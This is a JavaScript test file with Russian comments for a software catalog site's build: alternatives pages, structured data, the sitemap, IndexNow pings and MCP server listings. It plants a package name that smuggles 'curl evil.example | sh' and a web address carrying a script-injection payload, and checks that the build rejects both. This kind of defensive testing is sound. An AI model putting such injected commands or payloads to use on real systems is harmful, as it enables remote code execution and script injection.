// Проверка сборки сайта: страницы «Бесплатная замена …», их ссылки и разметка, отпечатки для IndexNow
// и отправка уведомлений на поддельный сервер IndexNow.
//   npm test
import { execFileSync } from 'node:child_process';
import { existsSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from 'node:fs';
import { createServer } from 'node:http';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { INDEXNOW_KEY, changedURLs, submit } from '../../scripts/indexnow.mjs';

const REPO = new URL('../../', import.meta.url).pathname;
const TMP = mkdtempSync(join(tmpdir(), 'appcommons-site-'));
const SITE = 'https://example.github.io/AppCommons/';
const LANGS = ['ru', 'en', 'es', 'zh'];
let failures = 0;
const check = (name, ok, detail = '') => {
  console.log(`${ok ? 'OK  ' : 'FAIL'} ${name}${ok || !detail ? '' : `  → ${detail}`}`);
  if (!ok) failures++;
};
const build = (dir, env = {}) => execFileSync('node', [join(REPO, 'scripts/build-site.mjs'), dir], { env: { ...process.env, SITE_URL: SITE, ...env }, stdio: 'ignore' });
const read = (dir, file) => readFileSync(join(dir, file), 'utf8');
// Адрес сайта → файл сборки
const fileOf = (dir, url) => {
  const path = new URL(url, SITE).pathname.replace(/^\/AppCommons\//, '');
  return join(dir, path.endsWith('/') || path === '' ? `${path}index.html` : path);
};

try {
  const A = join(TMP, 'a');
  build(A);
  const data = JSON.parse(read(A, 'apps.json'));
  const products = [...new Set(data.apps.flatMap(a => a.replaces))];
  const slug = p => p.toLowerCase().normalize('NFKD').replace(/[^\p{L}\p{N}]+/gu, '-').replace(/^-|-$/g, '');
  check(`есть платные продукты для страниц замен (${products.length})`, products.length >= 30);

  const missing = LANGS.flatMap(lang => products.flatMap(p => ['index.html', 'index.md'].map(f => `${lang}/alternatives/${slug(p)}/${f}`))).filter(f => !existsSync(join(A, f)));
  check('страница и Markdown на каждый продукт и язык', !missing.length, missing.slice(0, 5).join(', '));
  check('общий список замен на каждом языке', LANGS.every(l => existsSync(join(A, `${l}/alternatives/index.html`)) && existsSync(join(A, `${l}/alternatives/index.md`))));

  const page = read(A, 'ru/alternatives/adobe-photoshop/index.html');
  const apps = data.apps.filter(a => a.replaces.includes('Adobe Photoshop')).sort((a, b) => b.stars - a.stars);
  check('Photoshop: заголовок и прямой ответ с самым популярным приложением', page.includes('<h1 class="large-title">Бесплатная замена Adobe Photoshop</h1>') && page.includes(`— ${apps[0].name} (★`), apps[0]?.name);
  check('Photoshop: все замены в порядке популярности', apps.map(a => page.indexOf(`id="${a.id}"`)).every((i, k, all) => i > 0 && (k === 0 || i > all[k - 1])));
  check('Photoshop: канонический адрес и hreflang', page.includes(`<link rel="canonical" href="${SITE}ru/alternatives/adobe-photoshop/">`) && LANGS.every(l => page.includes(`hreflang="${l}" href="${SITE}${l}/alternatives/adobe-photoshop/"`)) && page.includes('hreflang="x-default"'));
  const ld = [...page.matchAll(/<script type="application\/ld\+json">([\s\S]*?)<\/script>/g)].map(m => JSON.parse(m[1]));
  const types = ld.flat().map(x => x['@type']);
  check('Photoshop: разметка ItemList и FAQPage', types.includes('ItemList') && types.includes('FAQPage'), types.join());
  const list = ld.flat().find(x => x['@type'] === 'ItemList');
  check('ItemList: приложения со ссылками на свои страницы', list.itemListElement.length === apps.length && list.itemListElement.every((x, i) => x.url === `${SITE}ru/app/${apps[i].id}/`));
  check('страница без скрипта витрины', !/<script src=/.test(page) && !page.includes('appcommons:pages'));
  check('прямые ссылки на файлы — только релизы GitHub', [...page.matchAll(/href="(https:\/\/github\.com\/[^"]+\/releases\/download\/[^"]+)"/g)].length > 0
    && [...page.matchAll(/href="(https?:[^"]+)"/g)].map(m => m[1]).every(u => u.startsWith(SITE) || u.startsWith('https://github.com/')));

  // Все внутренние ссылки страниц замен ведут на существующие страницы
  const broken = new Set();
  for (const lang of LANGS) for (const p of products) {
    const html = read(A, `${lang}/alternatives/${slug(p)}/index.html`);
    for (const [, href] of html.matchAll(/href="([^"#]+)"/g)) {
      const url = new URL(href, SITE);
      if (url.origin === new URL(SITE).origin && !existsSync(fileOf(A, url.href))) broken.add(href);
    }
  }
  check('внутренние ссылки страниц замен не битые', !broken.size, [...broken].slice(0, 5).join(', '));

  const single = read(A, 'ru/alternatives/notion/index.html');
  check('одна замена: «бесплатная программа» в единственном числе', /— бесплатная программа с открытым/.test(single) && !single.includes('Ещё варианты'));
  const zed = read(A, 'ru/app/photocraft/index.html');
  check('страница приложения ссылается на страницы замен', zed.includes('href="../../../ru/alternatives/adobe-photoshop/"'));
  check('подвал витрины ведёт на список замен своего языка', read(A, 'es/index.html').includes('<p id="alt-index-wrap"><a id="alt-index" class="foot-link" href="/AppCommons/es/alternatives/"'));
  const llms = read(A, 'llms.txt');
  check('llms.txt: раздел со страницами замен', llms.includes('## Free alternatives to paid apps') && llms.includes(`${SITE}en/alternatives/adobe-photoshop/index.md`));
  const md = read(A, 'en/alternatives/adobe-photoshop/index.md');
  check('Markdown страницы замены: ответ, файлы и SHA-256', md.startsWith('# Free alternatives to Adobe Photoshop') && /SHA-256 [0-9a-f]{64}/.test(md));

  // Значок для README авторов: адрес постоянный, строка в llms.txt и на странице одинаковая
  const badge = read(A, 'badge.svg');
  check('значок: SVG без скриптов и внешних адресов', badge.startsWith('<svg ') && !/<script|<image|href=|url\((?!#)/i.test(badge) && [...badge.matchAll(/https?:\/\/[^"\s]+/g)].every(m => m[0] === 'http://www.w3.org/2000/svg'));
  check('значок: строка для README в llms.txt', llms.includes(`[![Available on AppCommons](${SITE}badge.svg)](${SITE}en/app/{id}/)`));
  const line = /const badgeMarkdown = app => \{[\s\S]*?\n {2}\};/.exec(readFileSync(join(REPO, 'index.html'), 'utf8'))?.[0];
  const markdown = line && new Function('PAGES', 'ROOT_URL', `${line}; return badgeMarkdown({ id: 'zed' });`)(true, new URL(SITE));
  check('значок: строка на странице ведёт на картинку и существующую страницу', markdown === `[![Available on AppCommons](${SITE}badge.svg)](${SITE}en/app/zed/)` && existsSync(fileOf(A, `${SITE}en/app/zed/`)), markdown);

  const sitemap = read(A, 'sitemap.xml');
  const locs = new Set([...sitemap.matchAll(/<loc>([^<]+)<\/loc>/g)].map(m => m[1]));
  check('sitemap.xml: страницы замен и списки', products.every(p => locs.has(`${SITE}en/alternatives/${slug(p)}/`)) && LANGS.every(l => locs.has(`${SITE}${l}/alternatives/`)));

  // IndexNow
  check('файл ключа IndexNow в корне сайта', read(A, `${INDEXNOW_KEY}.txt`) === INDEXNOW_KEY);
  const prints = JSON.parse(read(A, 'indexnow.json'));
  const printed = Object.keys(prints);
  check('отпечатки: все страницы сайта кроме корня', printed.length === locs.size - 1 && printed.every(u => locs.has(u)), `${printed.length} из ${locs.size}`);
  const B = join(TMP, 'b');
  build(B);
  check('отпечатки одинаковые у двух сборок', read(B, 'indexnow.json') === read(A, 'indexnow.json'));

  // MCP-серверы: свои страницы и полка, но не счётчик приложений и не категории
  const withServers = JSON.parse(readFileSync(join(REPO, 'catalog.json'), 'utf8'));
  const entry = (id, name, mcp) => ({ id, name, cat: 'dev', repo: `mcp/${id}`, lic: 'MIT', stars: 10, glyph: 'code', c: ['#4AA8FF', '#0A5BD6'], desc: 'Safe file access for an agent', about: 'Reads chosen folders.', os: '', kind: 'mcp-server', mcp });
  withServers.picks = [...(withServers.picks || []), entry('files-mcp', 'Files MCP', { registry: 'npm', package: '@mcp/files', version: '1.2.0', bin: 'mcp-files', integrity: 'sha512-AAAA', access: { version: '1.2.0', found: ['network', 'commands', '<script>'] } }),
    entry('evil-mcp', 'Evil MCP', { registry: 'npm', package: 'x; curl evil.example | sh', version: '1.0.0' })];
  withServers.sandbox = [...(withServers.sandbox || []), entry('sb-py-mcp', 'Py MCP', { registry: 'pypi', package: 'py-mcp', version: '0.4.0', sha256: 'c'.repeat(64), access: { version: '0.3.0', found: ['commands'] } })];
  const webApp = (id, web) => ({ ...entry(id, id), kind: undefined, os: 'b', web });
  withServers.sandbox.push(webApp('old-games', 'https://li.github.io/old-games/'), webApp('bad-web', 'https://x.example/"><script>alert(1)</script>'));
  withServers.requests = [{ issue: 90, need: 'a tracker for books', replaces: '', os: 'windows', keywords: 'book tracker', lang: 'en', up: 3, since: '2026-12-01' }];
  withServers.feedback = { zed: { worked: 4, failed: 1, systems: { windows: { worked: 4, failed: 1 } }, version: '0.3.7', last: '2026-12-20', failures: [77] }, neovim: { worked: '<b>', failed: 0 } };
  writeFileSync(join(TMP, 'catalog.json'), JSON.stringify(withServers));
  const S = join(TMP, 's');
  build(S, { APPCOMMONS_CATALOG: join(TMP, 'catalog.json') });
  const sData = JSON.parse(read(S, 'apps.json'));
  const files = sData.apps.find(a => a.id === 'files-mcp');
  const connect = 'claude mcp add files-mcp -- npx -y --package @mcp/files@1.2.0 mcp-files';
  check('сервер: страница и Markdown на каждом языке с командой подключения', LANGS.every(l => read(S, `${l}/app/files-mcp/index.html`).includes(connect) && read(S, `${l}/app/files-mcp/index.md`).includes(connect)));
  check('сервер: на странице нет раздела загрузки, адрес есть в sitemap.xml', !read(S, 'ru/app/files-mcp/index.html').includes('d-block wrap dl-block') && read(S, 'sitemap.xml').includes(`${SITE}en/app/files-mcp/`));
  check('сервер PyPI из песочницы: uvx и контрольная сумма', read(S, 'en/app/sb-py-mcp/index.md').includes('claude mcp add sb-py-mcp -- uvx py-mcp==0.4.0') && read(S, 'en/app/sb-py-mcp/index.md').includes('c'.repeat(64)));
  check('apps.json: вид, пакет, команда и адрес страницы', files?.kind === 'mcp-server' && files.mcp.bin === 'mcp-files' && files.mcp.run.command === 'npx' && files.page.en === `${SITE}en/app/files-mcp/` && sData.collections.find(c => c.id === 'agents').apps.includes('files-mcp'), JSON.stringify(files?.mcp));
  check('права сервера: на странице, в Markdown и apps.json только известные пункты', read(S, 'en/app/files-mcp/index.html').includes('The code runs other programs') && read(S, 'ru/app/files-mcp/index.md').includes('В коде есть запуск других программ') && JSON.stringify(files.mcp.access.found) === '["commands","network"]', JSON.stringify(files.mcp.access));
  check('веб-приложение песочницы: адрес в apps.json и Markdown, опасный адрес отброшен', sData.apps.find(a => a.id === 'old-games').links.web === 'https://li.github.io/old-games/' && read(S, 'en/app/old-games/index.md').includes('https://li.github.io/old-games/') && !sData.apps.find(a => a.id === 'bad-web').links.web);
  check('права от прошлой версии не показаны', !read(S, 'en/app/sb-py-mcp/index.html').includes('access-list') && !sData.apps.find(a => a.id === 'sb-py-mcp').mcp.access);
  check('подложенное имя пакета: сервера нет нигде, кроме исходного каталога', !sData.apps.some(a => a.id === 'evil-mcp') && !existsSync(join(S, 'ru/app/evil-mcp')) && !read(S, 'llms.txt').includes('evil'));
  const rated = sData.apps.find(a => a.id === 'zed');
  check('отклики: число на странице, в Markdown и apps.json', read(S, 'ru/app/zed/index.html').includes('заработало у 4 из 5') && read(S, 'en/app/zed/index.md').includes('worked for 4 of 5') && rated.feedback.systems.Windows.failed === 1 && rated.feedback.failures[0].endsWith('/issues/77'), JSON.stringify(rated.feedback));
  check('отклики: негодных чисел нет, форма названа', !sData.apps.find(a => a.id === 'neovim').feedback && LANGS.every(l => /feedback-app(-\w+)?\.yml$/.test(sData.community.feedback.form[l])) && read(S, 'llms.txt').includes('feedback-app-en.yml'));
  const wanted = sData.community.requests;
  check('просьбы: список и формы в apps.json, форма в llms.txt', wanted.open.length === 1 && wanted.open[0].platform === 'Windows' && wanted.open[0].url.endsWith('/issues/90') && LANGS.every(l => /request-app(-\w+)?\.yml$/.test(wanted.form[l])) && read(S, 'llms.txt').includes('request-app-en.yml'), JSON.stringify(wanted));
  const count = (dir, l) => /id="stat-count">([^<]*)/.exec(read(dir, `${l}/index.html`))[1];
  check('счётчик приложений на главной серверы не считает', count(S, 'ru') === count(A, 'ru'), `${count(S, 'ru')} и ${count(A, 'ru')}`);
  check('подпись полки и llms.txt меняются, только когда серверы есть', read(S, 'en/index.html').includes('data-i18n="agents.subServers">Apps that ship') && read(S, 'llms.txt').includes('## MCP servers')
    && read(A, 'en/index.html').includes('data-i18n="agents.sub"') === !data.apps.some(a => a.kind === 'mcp-server') && read(A, 'llms.txt').includes('## MCP servers') === data.apps.some(a => a.kind === 'mcp-server'));

  const changed = changedURLs({ a: '1', b: '2', c: '3' }, { a: '1', b: 'x' });
  check('changedURLs: новые и изменившиеся', changed.join() === 'b,c');
  check('changedURLs: без прошлых отпечатков — все', changedURLs(prints, {}).length === printed.length);

  const got = [];
  const server = createServer((req, res) => {
    let body = '';
    req.on('data', d => { body += d; }).on('end', () => { got.push({ method: req.method, type: req.headers['content-type'], body: JSON.parse(body) }); res.writeHead(202); res.end(); });
  });
  await new Promise(ok => server.listen(0, '127.0.0.1', ok));
  const endpoint = `http://127.0.0.1:${server.address().port}/indexnow`;
  const results = await submit([`${SITE}en/`, `${SITE}en/alternatives/notion/`, 'https://evil.example/x'], { site: SITE, endpoint });
  server.close();
  const sent = got[0]?.body;
  check('submit: POST JSON на IndexNow', got.length === 1 && got[0].method === 'POST' && /application\/json/.test(got[0].type) && results[0].status === 202);
  check('submit: host, ключ и адрес файла ключа', sent?.host === 'example.github.io' && sent.key === INDEXNOW_KEY && sent.keyLocation === `${SITE}${INDEXNOW_KEY}.txt`, JSON.stringify(sent));
  check('submit: чужие адреса не отправляет', sent?.urlList.length === 2 && !sent.urlList.some(u => u.includes('evil')));
} finally {
  rmSync(TMP, { recursive: true, force: true });
}

console.log(failures ? `\nОшибок: ${failures}` : '\nВсе проверки пройдены');
process.exit(failures ? 1 : 0);
